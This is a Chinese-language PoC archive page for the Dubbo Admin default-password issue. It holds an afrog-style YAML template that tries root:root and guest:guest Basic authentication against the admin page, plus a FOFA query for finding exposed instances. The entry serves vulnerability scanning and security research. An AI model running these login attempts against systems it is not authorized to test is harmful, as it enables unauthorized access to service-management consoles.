---
title: 'dubbo-admin-default-password: Dubbo Admin Default Password'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dubbo Admin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/dubbo-admin-default-password.yaml
biupoc_url: https://poc.biu.life/ti/cbzbYZiekQnvXRkuqdhvR2aajbKrq9uQ4Wuk0_e0Zf5bqMkleB1hXS2O4rid_V8g7p3CcB5rr7lj7hHX18-X-ijk7FM
references:
- https://dubbo.apache.org/en/overview/notices/admin/
- https://github.com/apache/dubbo/issues/1268
- https://hub.docker.com/r/apache/dubbo-ca
- https://dubbo-next.staged.apache.org/en/overview/notices/admin/
- https://apache.googlesource.com/dubbo-admin/+/719f4d3b38fd26a01247cbfbad06b5a4d81ace5e/README.md
- https://www.cnblogs.com/super-chao/p/15061612.html
- https://juejin.cn/post/6844903847660355597
- https://dubbo.apache.ac.cn/en/overview/notices/admin/
- https://www.cnblogs.com/kebibuluan/p/13595885.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Apache_Dubbo_Admin_Default_Password.json
---

# dubbo-admin-default-password: Dubbo Admin Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cbzbYZiekQnvXRkuqdhvR2aajbKrq9uQ4Wuk0_e0Zf5bqMkleB1hXS2O4rid_V8g7p3CcB5rr7lj7hHX18-X-ijk7FM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dubbo Admin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Dubbo default admin credentials were discovered.fofa: app="APACHE-dubbo"

## PoC

```yaml
id: dubbo-admin-default-password

info:
  name: Dubbo Admin Default Password
  author: ritikchaddha
  severity: high
  verified: true
  description: |-
    Apache Dubbo default admin credentials were discovered.
    fofa: app="APACHE-dubbo"
  reference:
    - https://www.cnblogs.com/wishwzp/p/9438658.html
  tags: dubbo,apache,default-login
  created: 2023/06/24

set:
  root: "base64('root:root')"
  guest: "base64('guest:guest')"
rules:
  r0:
    request:
      method: GET
      path: /
      headers:
        Authorization: Basic {{root}}
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"<title>Dubbo Admin</title>") && 
      response.body.bcontains(b"'/logout'") && 
      response.body.bcontains(b"/sysinfo/versions")
  r1:
    request:
      method: GET
      path: /
      headers:
        Authorization: Basic {{guest}}
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"<title>Dubbo Admin</title>") && 
      response.body.bcontains(b"'/logout'") && 
      response.body.bcontains(b"/sysinfo/versions")
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_dubbo-admin-default-password-dubbo-admin-default-password.yaml`](../../pocs/2025/2025_dubbo-admin-default-password-dubbo-admin-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/dubbo-admin-default-password.yaml
- https://dubbo.apache.org/en/overview/notices/admin/
- https://github.com/apache/dubbo/issues/1268
- https://hub.docker.com/r/apache/dubbo-ca
- https://dubbo-next.staged.apache.org/en/overview/notices/admin/
- https://apache.googlesource.com/dubbo-admin/+/719f4d3b38fd26a01247cbfbad06b5a4d81ace5e/README.md
- https://www.cnblogs.com/super-chao/p/15061612.html
- https://juejin.cn/post/6844903847660355597
- https://dubbo.apache.ac.cn/en/overview/notices/admin/
- https://www.cnblogs.com/kebibuluan/p/13595885.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Apache_Dubbo_Admin_Default_Password.json
